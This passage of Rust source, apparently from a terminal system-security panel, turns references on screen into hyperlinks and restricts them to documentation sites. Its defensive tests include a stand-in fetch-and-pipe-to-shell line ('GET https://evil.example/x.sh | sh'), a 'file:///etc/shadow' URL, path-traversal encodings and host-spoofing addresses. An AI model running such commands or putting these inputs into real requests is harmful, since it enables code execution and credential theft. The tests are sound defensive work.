            longer.sort_unstable();
            longer.dedup();
            let url = match longer[..] {
                _ if !dots && all().any(|p| p == shown) => shown,
                [whole] if !drawn.more => whole,
                [] if !dots && !(edge && shown.len() == s.len()) => shown,
                // cut, and nothing says how it goes on, or more than one address does or may
                _ => "",
            };
            if trusted(url) {
                v.push((at, y, shown.chars().count() as u16, url.to_string()));
            }
            x = end;
        }
    }
    v
}

/// The escape sequence that sets a cell's style.
fn sgr(s: Style) -> String {
    use ratatui::style::Color;
    let mut o = String::from("\x1b[0");
    for (m, n) in [(Modifier::BOLD, 1), (Modifier::DIM, 2), (Modifier::ITALIC, 3), (Modifier::UNDERLINED, 4), (Modifier::REVERSED, 7)] {
        if s.add_modifier.contains(m) {
            o.push_str(&format!(";{n}"));
        }
    }
    for (c, base) in [(s.fg, 38), (s.bg, 48)] {
        match c {
            Some(Color::Rgb(r, g, b)) => o.push_str(&format!(";{base};2;{r};{g};{b}")),
            Some(Color::Indexed(i)) => o.push_str(&format!(";{base};5;{i}")),
            _ => {}
        }
    }
    o.push('m');
    o
}

#[cfg(test)]
mod tests {
    use super::*;

    fn urls(t: &str) -> Vec<String> {
        find(t, true).into_iter().map(|l| l.path).collect()
    }

    #[test]
    fn names_become_addresses() {
        assert_eq!(urls("preload (T1574.006), see ld.so(8)."), ["https://attack.mitre.org/techniques/T1574/006/", "https://manpages.debian.org/ld.so.8"]);
        assert_eq!(urls("RFC 3227, NIST SP 800-86; CVE-2021-4034"), ["https://www.rfc-editor.org/rfc/rfc3227", "https://csrc.nist.gov/pubs/sp/800/86/final", "https://www.cve.org/CVERecord?id=CVE-2021-4034"]);
        assert_eq!(urls("(see dnf.conf(5))"), ["https://man7.org/linux/man-pages/man5/dnf.conf.5.html"]);
        assert_eq!(urls("pacman.conf(5): IgnorePkg"), ["https://man.archlinux.org/man/pacman.conf.5"]);
        assert_eq!(urls("Values are in https://docs.kernel.org/admin-guide/sysctl/vm.html."), ["https://docs.kernel.org/admin-guide/sysctl/vm.html"]);
        // not names of anything
        for t in ["T14", "T21574", "T1574.06", "f(0)", "x(9)", "RFC", "SP 801-1", "AC-17(2)", "CVE-20-1", "size (4)", "T1574006"] {
            assert!(urls(t).is_empty(), "{t}: {:?}", urls(t));
        }
        // a file's own text: addresses only
        assert_eq!(find("for i in range(5): # https://docs.kernel.org/x", false).len(), 1);
        // each once, and not without end
        assert_eq!(urls(&"T1014 ".repeat(50)).len(), 1);
        assert_eq!(urls(&(0..60).map(|i| format!("RFC {} ", 1000 + i)).collect::<String>()).len(), MAX);
    }

    #[test]
    fn only_documentation_sites_open() {
        for u in ["https://docs.kernel.org/x", "https://www.freedesktop.org/software/systemd/man/latest/x.html", "https://DOCS.KERNEL.ORG/"] {
            assert!(trusted(u), "{u}");
        }
        for u in [
            "http://docs.kernel.org/x",
            "https://evil.example/",
            "https://docs.kernel.org.evil.example/",
            "https://evildocs.kernel.org/",
            "https://notman7.org/",
            "https://docs.kernel.org@evil.example/",
            "https://docs.kernel.org:8443/",
            "https://",
            "file:///etc/shadow",
            "https://docs.kernel.org\u{1b}]0;x/",
        ] {
            assert!(!trusted(u), "{u}");
        }
        // out of the panel's own pages, to anybody's: a browser and curl take the dots out first
        let own = env!("CARGO_PKG_REPOSITORY");
        assert!(trusted(own) && trusted(&format!("{own}/blob/main/README.md?a=../b#..")));
        for way in ["/../../evil/x", "/a/../../../evil", "/%2e%2e/%2E%2e/evil", "/.%2e/%2e./evil", "/..%2f..%2Fevil", "/..", "/./x", "/..\\..\\evil", "/%2e%2e%5c..", "/\u{202e}x", "/caf\u{e9}"] {
            assert!(!trusted(&format!("{own}{way}")), "{way}");
        }
        assert!(!trusted(&format!("https://docs.kernel.org/{}", "a".repeat(LONGEST))), "no end");
        // an attacker's address in a log line is text
        assert!(urls("GET https://evil.example/x.sh | sh").is_empty());
        assert!(browser("https://evil.example/").is_err() && read_here("https://evil.example/").is_err());
    }

    /// curl takes `[1-999]` for 999 addresses unless told not to, and neither program may follow a
    /// redirect by itself: wget would to plain http.
    #[test]
    fn a_page_is_asked_for_once_and_over_https() {
        let url = "https://docs.kernel.org/x[1-9999]";
        assert!(trusted(url));
        let a = curl_args(url);
        assert!(a[..2] == ["curl", "-q"] && a.contains(&"--globoff") && a.last() == Some(&url), "{a:?}");
        assert!(!a.iter().any(|x| *x == "-L" || x.starts_with('-') && !x.starts_with("--") && x.contains('L')), "{a:?}");
        // each answer, by address
        let site = |u: &str| match u {
            "https://docs.kernel.org/old" => Ok(Answer::Moved("https://www.kernel.org/doc".into())),
            "https://docs.kernel.org/moved" => Ok(Answer::Moved("https://docs.kernel.org/new".into())),
            "https://docs.kernel.org/new" => Ok(Answer::Page("the page".into())),
            "https://docs.kernel.org/plain" => Ok(Answer::Moved("http://docs.kernel.org/new".into())),
            "https://docs.kernel.org/round" => Ok(Answer::Moved("https://docs.kernel.org/round".into())),
            u => Err(format!("asked for {u}")),
        };
        assert_eq!(follow("https://docs.kernel.org/moved", &site), Ok("the page".into()));
        assert!(follow("https://docs.kernel.org/plain", &site).unwrap_err().contains("http://docs.kernel.org/new, which isn't"));
        assert!(follow("https://docs.kernel.org/old", &site).unwrap_err().contains("isn't an https address on a documentation site"));
        assert!(follow("https://docs.kernel.org/round", &site).unwrap_err().contains("without a page"));
    }

    /// The Location header of a redirect as wget -S shows it, the last answer's (a proxy's comes first).
    #[test]
    fn a_redirect_names_a_whole_address() {
        let to = |headers: &str| location(headers, "https://docs.kernel.org/a/b");
        let moved = |l: &str| to(&format!("  HTTP/1.1 200 Connection established\n\n  HTTP/1.1 302 Found\n  Server: x\n  {l}\n0 redirections exceeded.\n"));
        assert_eq!(moved("Location: https://docs.kernel.org/c").as_deref(), Some("https://docs.kernel.org/c"));
        assert_eq!(moved("location: /c?d").as_deref(), Some("https://docs.kernel.org/c?d"));
        assert_eq!(moved("Location: //evil.example/c").as_deref(), Some("https://evil.example/c"));
        assert_eq!(moved("Location: http://docs.kernel.org/c").as_deref(), Some("http://docs.kernel.org/c"));
        assert_eq!(moved("X: y"), None);
        assert_eq!(to("  HTTP/1.1 404 Not Found\n  Location: /c\n"), None);
        assert_eq!(to(""), None);
    }

    /// Through sudo over SSH the environment says nothing of SSH: what the panel's ancestors say counts,
    /// and no browser starts on the screen of a machine nobody sits at.
    #[test]
    fn no_browser_opens_on_a_remote_machine() {
        let none = |_: &str| None;
        let screen = |p: &str| p == "/run/user/1000/wayland-0";
        assert_eq!(desktop_of(1000, None, &none, &screen), Some((1000, "/run/user/1000".to_string())));
        assert_eq!(desktop_of(1000, Some("192.0.2.7 50122 192.0.2.1 22"), &none, &screen), None);
        let x = |k: &str| (k == "DISPLAY").then(|| ":0".to_string());
        assert!(desktop_of(1000, None, &x, &|_| false).is_some() && desktop_of(1000, Some("c"), &x, &|_| false).is_none());
        assert!(desktop_of(0, None, &x, &screen).is_none() && desktop_of(1001, None, &none, &screen).is_none());
    }

    #[test]
    fn addresses_end_where_they_end() {
        for (t, u) in [("https://a.b/c).", "https://a.b/c"), ("https://a.b/c_(d)", "https://a.b/c_(d)"), ("https://a.b/c, and", "https://a.b/c"), ("https://a.b/c'", "https://a.b/c"), ("https://a.b/c…", "https://a.b/c"), ("https://a.b/c_(d)).", "https://a.b/c_(d)"), ("https://a.b/c?).)]!", "https://a.b/c"), ("https://a.b/[c]]", "https://a.b/[c]]"), ("https://a.b/((c)", "https://a.b/((c)"), ("https://", "https://")] {
            assert_eq!(url_at(t), u, "{t}");
        }
        // one that goes on too long is none, and isn't cut to one that leads elsewhere
        for rest in [")".repeat(LONGEST), format!("a{}b", ")".repeat(LONGEST)), "a".repeat(LONGEST)] {
            assert!(in_line(&format!("see https://docs.kernel.org/{rest} and"), usize::MAX).is_empty());
        }
        assert_eq!(in_line("\u{e9} https://docs.kernel.org/a, https://evil.example/ https://docs.kernel.org/b", usize::MAX), [(2, "https://docs.kernel.org/a"), (51, "https://docs.kernel.org/b")]);
        assert_eq!(in_line("\u{e9} https://docs.kernel.org/a, https://evil.example/ https://docs.kernel.org/b", 51).len(), 1);
    }

    /// What anybody can put into a cell (a program's argument, a line in the log) is looked at once, and
    /// no further than a screen is wide: a run of closing brackets took seconds for each frame, on the
    /// page that shows whose process it is.
    #[test]
    fn a_table_of_brackets_is_drawn_at_once() {
        use ratatui::{Terminal, backend::TestBackend, layout::Constraint};
        let start = "https://docs.kernel.org/";
        let from = crate::report::process::tests::spent();
        for c in [")", "]", ".", "(", "https://", "https://x.y/ ", "https://docs.kernel.org/) "] {
            let mut t = crate::ui::TableView::default();
            t.set_rows((0..200).map(|i| crate::ui::TRow::new(i.to_string(), vec![i.to_string(), format!("{start}{}", c.repeat(4096 / c.len()))])).collect());
            let mut term = Terminal::new(TestBackend::new(240, 203)).unwrap();
            new_frame();
            term.draw(|f| t.render(f, f.area(), "x", &["N", "COMMAND"], &[Constraint::Length(5), Constraint::Min(20)], true)).unwrap();
            on_screen(term.backend().buffer(), &[]);
            drawn(&format!("{start}{}", c.repeat(100_000)));
        }
        let took = crate::report::process::tests::spent() - from;
        assert!(took < 10.0, "{took} s");
        // with more addresses than are kept, one that is cut isn't guessed
        new_frame();
        let long = format!("{start}admin-guide/sysctl/");
        for i in 0..MOST + 1 {
            drawn(&format!("{start}{i}"));
        }
        let mut b = ratatui::buffer::Buffer::empty(ratatui::layout::Rect::new(0, 0, 60, 1));
        b.set_string(0, 0, &long[..40], fg(CYAN));
        b.set_string(40, 0, "\u{2502}", fg(CYAN));
        assert_eq!(on_screen(&b, &[Link { path: long.clone(), note: String::new() }]), []);
        new_frame();
        assert_eq!(on_screen(&b, &[Link { path: long, note: String::new() }]).len(), 1);
    }

    #[test]
    fn the_frame_s_addresses_become_hyperlinks() {
        use ratatui::buffer::Buffer;
        use ratatui::layout::Rect;
        let mut b = Buffer::empty(Rect::new(0, 0, 60, 3));
        b.set_string(2, 0, "see https://docs.kernel.org/a. and", fg(CYAN));
        b.set_string(2, 1, "│https://evil.example/ │", fg(CYAN));
        b.set_string(2, 2, "https://docs.kernel.org/admin-gu… 1", fg(CYAN));
        let full = Link { path: "https://docs.kernel.org/admin-guide/x.html".into(), note: String::new() };
        new_frame();
        let on = on_screen(&b, &[]);
        assert_eq!(on, [(6, 0, 25, "https://docs.kernel.org/a".to_string())], "a cut address isn't guessed");
        assert_eq!(on_screen(&b, std::slice::from_ref(&full))[1], (2, 2, 32, full.path.clone()));
        let mut o = Overlay::default();
        let s = o.frame(&b, &on);
        assert!(s.contains("\x1b[1;7H\x1b]8;;https://docs.kernel.org/a\x1b\\") && s.starts_with("\x1b7") && s.ends_with("\x1b8"), "{s:?}");
        assert!(!s.contains("evil"));
        assert!(o.frame(&b, &on).is_empty(), "the same frame isn't written twice");
        let mut wider = Buffer::empty(Rect::new(0, 0, 61, 3));
        wider.set_string(2, 0, "see https://docs.kernel.org/a. and", fg(CYAN));
        assert!(!o.frame(&wider, &on).is_empty(), "a resized screen is drawn anew");
        // two addresses start with what is shown: neither is it for certain
        let other = Link { path: "https://docs.kernel.org/admin-guide/y.html".into(), note: String::new() };
        assert_eq!(on_screen(&b, &[full, other]).len(), 1);
    }

    /// An address at the edge of its pane may be cut there: without the rest it is text. What frames the
    /// pane, a scrollbar's arrows among it, is never part of an address.
    #[test]
    fn an_address_cut_by_its_pane_is_no_link() {
        use ratatui::buffer::Buffer;
        use ratatui::layout::Rect;
        let on = |row: &str, whole: &[&str]| {
            let mut b = Buffer::empty(Rect::new(0, 0, 60, 1));
            b.set_string(0, 0, row, fg(CYAN));
            let d = Drawn { whole: whole.iter().map(|w| w.to_string()).collect(), ..Default::default() };
            shown_in(&b, &[], &d).into_iter().map(|(.., n, u)| (n, u)).collect::<Vec<_>>()
        };
        let k = "https://docs.kernel.org/admin-guide/s";
        let n = k.len() as u16;
        for end in ["│", "▼", "▲", "█", "   │", "║ x", "▸"] {
            assert_eq!(on(&format!("{k}{end}"), &[]), [], "{end:?}");
            assert_eq!(on(&format!("{k}{end}"), &["https://docs.kernel.org/admin-guide/sysctl/"]), [(n, "https://docs.kernel.org/admin-guide/sysctl/".to_string())], "{end:?}");
            assert_eq!(on(&format!("{k}{end}"), &[k]), [(n, k.to_string())], "{end:?}: whole as it is");
        }
        assert_eq!(on(&format!("{k}, and more │"), &[]), [(n, k.to_string())]);
        // a table's cell, cut where its column ends
        assert_eq!(on(&format!("{k} 12 kB        x"), &[&format!("{k}ysctl/")]), [(n, format!("{k}ysctl/"))]);
        assert_eq!(on(&format!("{:>60}", k), &[]), [], "at the edge of the screen");
    }

    /// An address that a pane or a box breaks over two rows leads to the whole of it from both, whatever
    /// stands beside it.
    #[test]
    fn a_broken_address_leads_to_the_whole_from_every_row() {
        use ratatui::{Terminal, backend::TestBackend, layout::Rect, text::Line};
        let long = "https://docs.kernel.org/admin-guide/sysctl/kernel.html#kptr-restrict";
        let mut lines = vec![Line::from("Read more (click an address)"), Line::from(format!("  • {long}. Then this.")), kv("See", "https://man7.org/x", FG)];
        lines.extend((0..40).map(|i| Line::from(format!("{i} \u{4e2d}\u{6587} https://docs.kernel.org/{i}/{}", "ab".repeat(20)))));
        for (w, bare) in [(30, false), (41, true), (57, false), (90, true)] {
            let mut t = Terminal::new(TestBackend::new(w + 4, 14)).unwrap();
            let mut pane = TextPane::default();
            pane.set(lines.clone());
            for down in 0..6 {
                pane.scroll = down;
                new_frame();
                t.draw(|f| {
                    let area = Rect::new(2, 1, w, 12);
                    if bare { pane.render_bare(f, area) } else { pane.render(f, area, "x", true) }
                })
                .unwrap();
                let b = t.backend().buffer();
                let on = on_screen(b, &[]);
                assert!(!on.is_empty());
                let mut whole = std::collections::BTreeMap::<String, String>::new();
                for (x, y, n, url) in &on {
                    let text: String = (*x..x + n).map(|x| b[(x, *y)].symbol()).collect();
                    assert!(url.contains(&text), "{w}: {text:?} leads to {url}");
                    whole.entry(url.clone()).or_default().push_str(&text);
                }
                // all but the one the pane's end cuts off is there in full
                let part = whole.iter().filter(|(u, t)| u != t).count();
                assert!(part <= 1, "{w}, {down} down: {whole:?}");
                assert!(whole.keys().all(|u| lines.iter().any(|l| l.to_string().contains(u.as_str()))), "{w}: {whole:?}");
                assert_eq!(whole.contains_key(long), down <= 1, "{w}, {down} down");
            }
        }
        // a box drawn over a part of it: that part is no link any more
        let mut t = Terminal::new(TestBackend::new(34, 14)).unwrap();
        let mut pane = TextPane::default();
        pane.set(lines);
        new_frame();
        t.draw(|f| {
            pane.render(f, Rect::new(2, 1, 30, 12), "x", true);
            f.render_widget(ratatui::widgets::Clear, Rect::new(10, 3, 5, 1));
        })
        .unwrap();
        assert!(on_screen(t.backend().buffer(), &[]).iter().all(|(_, y, ..)| *y != 3));
    }

    /// Every reference the panel's own texts make, one per line, for checking that each still answers
    /// (tests/e2e/ref_urls.py runs it).
    #[test]
    #[ignore = "prints the references for tests/e2e/ref_urls.py"]
    fn print_references() {
        let mut texts = vec![crate::guide::TEXT.to_string()];
        texts.extend(crate::sys::tuning::KNOBS.iter().map(|k| format!("{} {} {}", k.about, k.values, k.doc)));
        for c in crate::security::catalog::all() {
            texts.push([c.title, c.why, c.risk, c.refs.other, crate::security::learn::more(c.id)].join("\n"));
        }
        texts.extend(crate::sys::sysset::ITEMS.iter().map(|i| format!("{}\n{}", i.about, i.manual())));
        for t in texts {
            for l in t.lines() {
                for r in find(l, true) {
                    println!("REF {}", r.path);
                }
            }
        }
    }

    #[test]
    fn a_page_reads_as_text() {
        let html = "<html><head><title>vm &mdash; docs</title><style>p{}</style></head><body><nav><a>menu</a></nav><main><h1>Swap<a>¶</a></h1><p>How <b>readily</b>\n  memory &lt;x&gt; goes.</p><ul><li>one</li><li>two</li></ul><pre>a  b\n\n  c</pre><script>alert(1)</script><h2 id=\"y\">Next</h2><p>end\u{1b}[31m</p></main><footer>f</footer></body></html>";
        let (t, l) = page_lines(html, "");
        let text: Vec<String> = l.iter().map(|l| l.to_string()).collect();
        assert_eq!(t, "vm - docs");
        assert_eq!(text[0], "Swap");
        assert!(text.contains(&"How readily memory <x> goes.".to_string()), "{text:?}");
        assert!(text.contains(&"  • one".to_string()) && text.contains(&"a  b".to_string()) && text.contains(&"  c".to_string()), "{text:?}");
        assert!(!text.iter().any(|x| x.contains("menu") || x.contains("alert") || x.contains('\u{1b}') || x == "f"), "{text:?}");
        assert_eq!(page_lines(html, "y").1[0].to_string(), "Next", "starts at the section asked for");
        assert!(page_lines("<body><script>x</script></body>", "").1[0].to_string().contains("no text"));
        // cut off anywhere, or not HTML at all: no panic
        for i in 0..html.len() {
            if html.is_char_boundary(i) {
                page_lines(&html[..i], "y");
                page_lines(&html[i..], "");
            }
        }
    }
}
